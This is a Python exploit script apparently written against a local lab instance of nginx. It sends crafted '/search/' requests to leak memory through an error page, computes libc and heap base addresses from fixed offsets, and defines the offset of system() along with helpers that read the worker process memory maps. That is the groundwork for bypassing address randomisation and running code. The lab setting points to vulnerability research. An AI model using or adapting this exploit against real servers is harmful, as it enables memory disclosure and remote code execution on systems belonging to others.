import os, socket, struct, subprocess, time, signal, re

PORT = int(os.environ.get("LAB_PORT", "19323"))
HOST = "127.0.0.1"
PREFIX = b"Search temporarily unavailable. Query: "
LEAK_LIBC_IDX = 1729
LEAK_LIBC_DELTA = -0x17492e0     # libc_base = ptr + delta
LEAK_HEAP_IDX = 1489
LEAK_HEAP_DELTA = 0x27618        # heap_base = ptr - delta
SYSTEM_OFF = 0x432c0

def send_raw(req, t=6, port=None):
    s = socket.socket(); s.settimeout(t); s.connect((HOST, port or PORT)); s.sendall(req); ch = []
    try:
        while True:
            d = s.recv(8192)
            if not d: break
            ch.append(d)
    except socket.timeout:
        pass
    s.close(); return b"".join(ch)

def leak(k=350, warm=40, port=None):
    for _ in range(warm):
        send_raw(b"GET /search/" + b"+" * 300 + b" HTTP/1.1\r\nHost:x\r\nConnection:close\r\n\r\n", port=port)
    resp = send_raw(b"GET /search/" + b"+" * k + b" HTTP/1.1\r\nHost:x\r\nConnection:close\r\n\r\n", port=port)
    h = resp.find(b"\r\n\r\n")
    body = resp[h+4:] if h >= 0 else b""
    return body[len(PREFIX):] if body.startswith(PREFIX) else b""

def derive(args):
    if len(args) < LEAK_LIBC_IDX + 8: return None, None
    lr = struct.unpack_from("<Q", args, LEAK_LIBC_IDX)[0]
    hr = struct.unpack_from("<Q", args, LEAK_HEAP_IDX)[0]
    if lr < 0x100000000 or hr < 0x100000000: return None, None
    return (lr + LEAK_LIBC_DELTA) & ~0xfff, hr - LEAK_HEAP_DELTA

def worker_pid(pattern="nginx: worker process"):
    try:
        return int(subprocess.check_output(["bash","-c","pgrep -f '%s' | head -1" % pattern]).decode().strip())
    except Exception:
        return None

def maps(pid):
    regs=[]
    for l in open("/proc/%d/maps" % pid):
        p=l.split(); lo,hi=[int(x,16) for x in p[0].split("-")]
        regs.append((lo,hi,p[1],p[5] if len(p)>5 else ""))
    return regs

def region_of(regs, v):
    for lo,hi,perms,name in regs:
        if lo <= v < hi: return (lo,hi,perms,name)
    return None

def child_worker(master_pid):
    out = subprocess.check_output(["bash","-c","ps -eo pid,ppid,cmd | awk '$2==%d && /worker/ {print $1}'" % master_pid]).decode().split()
    return int(out[0]) if out else None

def master_pid(pidfile="/tmp/nginx_src.pid"):
    return int(open(pidfile).read().strip())
